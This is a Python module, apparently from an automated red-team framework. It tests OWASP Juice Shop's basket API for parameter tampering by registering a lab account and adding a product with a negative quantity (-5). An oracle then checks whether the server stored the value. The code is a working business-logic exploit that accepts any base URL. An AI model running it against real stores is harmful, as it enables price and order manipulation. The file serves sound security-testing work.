"""Parameter tampering: basket quantity is not server-validated (Y-07, item 2).

Juice Shop's `POST /api/BasketItems` stores whatever `quantity` a client sends on a basket
item without checking it is a legitimate business value (>= 1): a negative quantity is
accepted and persisted exactly as sent, so the subtotal computed from it (unit price * stored
quantity) does not match the subtotal a correctly validated request would have produced. We
register a throwaway lab account, find a real product and its listed price via the product
search endpoint, then add that product to the basket with a tampered (negative) quantity.
`ParamTamperingOracle` judges from the created basket item's own response -- not a flag we
set -- whether the server actually kept the out-of-range value.

`juice_auth.login` discards the basket ID, so `_login_with_basket` re-parses the same login
response for `authentication.bid` as well as the token (same approach as `bola.py`, Y-07
item 1; kept as a local copy rather than a cross-import so each engine stays self-contained).
"""

import json

from red.adapters.http import HttpResult, HttpTool
from red.domains.web.juice_auth import LAB_PASSWORD, LOGIN_PATH, register
from red.lab import JUICE_SHOP
from red.verify.export_gate import keep
from red.verify.oracle import Candidate, Proof, Verdict, VerifiedFinding
from red.verify.oracles.oob import new_token
from red.verify.oracles.param_tampering import ParamTamperingOracle

PRODUCTS_PATH = "/rest/products/search"
BASKET_ITEMS_PATH = "/api/BasketItems"
VALID_QUANTITY = 1
TAMPERED_QUANTITY = -5  # outside the valid range (>=1), but still a plain int, not a malformed type


def _login_with_basket(
    http: HttpTool, base_url: str, email: str, password: str = LAB_PASSWORD,
) -> tuple[str | None, int | None]:
    """Like `juice_auth.login`, but also returns the account's own basket ID (`authentication.bid`)."""
    result = http.request("POST", base_url.rstrip("/") + LOGIN_PATH, json={"email": email, "password": password})
    if result.status != 200:
        return None, None
    try:
        auth = json.loads(result.text)["authentication"]
        token, bid = auth["token"], auth["bid"]
    except (ValueError, KeyError, TypeError):
        return None, None
    if not (isinstance(token, str) and token) or not isinstance(bid, int):
        return None, None
    return token, bid


def _first_product(http: HttpTool, base_url: str) -> tuple[int, float] | None:
    """The first product and its listed price from the product search, or None if unavailable."""
    result = http.request("GET", base_url.rstrip("/") + PRODUCTS_PATH, params={"q": ""})
    if result.status != 200:
        return None
    try:
        first = json.loads(result.text)["data"][0]
        product_id, price = first["id"], first["price"]
    except (ValueError, KeyError, IndexError, TypeError):
        return None
    if not isinstance(product_id, int) or not isinstance(price, (int, float)):
        return None
    return product_id, float(price)


def _add_to_basket(
    http: HttpTool, base_url: str, bearer: str, product_id: int, basket_id: int, quantity: int,
) -> HttpResult:
    return http.request(
        "POST", base_url.rstrip("/") + BASKET_ITEMS_PATH,
        json={"ProductId": product_id, "BasketId": basket_id, "quantity": quantity},
        headers={"Authorization": f"Bearer {bearer}"},
    )


def _stored_quantity(result: HttpResult) -> int | None:
    """The quantity Juice Shop actually persisted for the created basket item."""
    try:
        quantity = json.loads(result.text)["data"]["quantity"]
    except (ValueError, KeyError, TypeError):
        return None
    return quantity if isinstance(quantity, int) else None


def _candidate(base_url: str) -> Candidate:
    return Candidate(
        domain="business_logic",
        title="Parameter tampering: basket quantity is not server-validated",
        cwe_id="CWE-840",
        stride_category="Tampering",
        mitre_technique_id="T1190",
        target=base_url.rstrip("/") + BASKET_ITEMS_PATH,
        severity="medium",
    )


def run(
    http: HttpTool, *, base_url: str = JUICE_SHOP, email: str | None = None,
    tampered_quantity: int = TAMPERED_QUANTITY, valid_quantity: int = VALID_QUANTITY,
) -> VerifiedFinding | None:
    """Live attempt against a target. Returns a finding only if the oracle verifies it."""
    base = base_url.rstrip("/")
    candidate = _candidate(base)
    email = email or f"tamper-{new_token()}@horusmart.lab"

    def inconclusive(reason: str) -> VerifiedFinding | None:
        proof = Proof(ParamTamperingOracle.name, "a working account and a priced product", reason)
        return keep(candidate, Verdict.INCONCLUSIVE, proof)

    register(http, base, email)
    token, bid = _login_with_basket(http, base, email)
    if token is None or bid is None:
        return inconclusive(f"login failed for {email}")
    product = _first_product(http, base)
    if product is None:
        return inconclusive("no product with a usable price was found")
    product_id, unit_price = product

    accept_result = _add_to_basket(http, base, token, product_id, bid, tampered_quantity)

    verdict, proof = ParamTamperingOracle(
        accept_result, tampered_quantity=tampered_quantity, valid_quantity=valid_quantity,
        unit_price=unit_price, extract_quantity=_stored_quantity,
        requests=[
            {"method": "GET", "path": PRODUCTS_PATH, "note": f"product {product_id} priced at {unit_price}"},
            {
                "method": "POST", "path": BASKET_ITEMS_PATH,
                "note": f"quantity={tampered_quantity} (valid minimum is {valid_quantity})",
            },
        ],
    ).judge()
    return keep(candidate, verdict, proof)
